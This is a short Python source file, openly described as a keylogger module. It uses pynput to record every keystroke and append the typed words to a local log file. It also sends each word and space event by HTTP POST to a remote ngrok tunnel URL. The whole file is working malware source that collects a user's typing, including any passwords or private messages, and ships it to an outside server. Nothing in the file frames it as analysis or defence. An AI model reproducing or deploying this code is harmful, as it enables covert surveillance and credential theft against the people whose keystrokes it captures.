"""Keylogger module for capturing and sending keystrokes."""

from enum import Enum, auto
from pynput import keyboard
import httpx as http


char_literals = []
CURRENT_WORD = ""
SERVER_URL = "https://unbraceleted-lorenzo-futuramic.ngrok-free.dev/"
file = open("./logs/machine-logs/test.txt", "a")


class EventType(Enum):
    WORD = auto()
    SPACE = auto()


def handle_word_generation():
    """Handle word generation from character literals"""
    global CURRENT_WORD
    CURRENT_WORD = "".join(char_literals)
    char_literals.clear()
    file.write(CURRENT_WORD)
    http.post(SERVER_URL, data={"data": CURRENT_WORD, "eventType": EventType.WORD.name})
    CURRENT_WORD = ""


def handle_key_press(key):
    """Handle key press events by printing the key."""
    if key == keyboard.Key.ctrl_l:
        file.close()
        return False
    elif key == keyboard.Key.space:
        handle_word_generation()
        http.post(SERVER_URL, data={"data": key, "eventType": EventType.SPACE.name})
    else:
        char = key.char
        if char:
            char_literals.append(char)
    print(key)


if __name__ == "__main__":
    with keyboard.Listener(handle_key_press) as listener:
        listener.join()
